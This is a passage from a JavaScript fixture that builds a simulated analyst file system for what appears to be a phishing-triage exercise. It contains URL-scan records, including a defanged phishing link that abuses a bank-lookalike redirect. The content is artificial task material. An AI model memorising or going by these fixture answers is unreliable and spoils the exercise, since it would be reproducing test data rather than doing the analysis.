        'TLS cert      : CN=www.coldwaterbearings.example, issued 2026-09-01, valid 1 year',
        'Domain created: 2009-06-03',
        'Page title    : Order status | Coldwater Bearings',
        'Verdict       : No classification'
      ] },
      '/home/analyst/case-0216/urls/U6.txt': { owner: 'analyst', group: 'analyst', mode: '444', lines: [
        'U6  (link in "Secure message from First Prairie Bank", sent to dlang)',
        'Submitted URL : hxxps://www.fprairiebank[.]example/redirect?target=hxxps%3A%2F%2Ffprairie-secure[.]test%2Flogin',
        'Redirects     : 1  302  hxxps://www.fprairiebank[.]example/redirect?target=...',
        '                2  200  (decode the target parameter)',
        'Main IP       : 198.51.100.181',
        'Domain created: fprairie-secure.test 2027-02-14',
        'Page title    : First Prairie Bank Online',
        'Form action   : POST /login/verify (same host)',
        'Verdict       : Malicious (phishing)'
      ] },
      '/home/analyst/work/': { owner: 'analyst', group: 'analyst', mode: '750', mtime: '2027-02-15 09:00' },
      '/tmp/': { dir: true, mode: '1777' }
    }
  });
})();
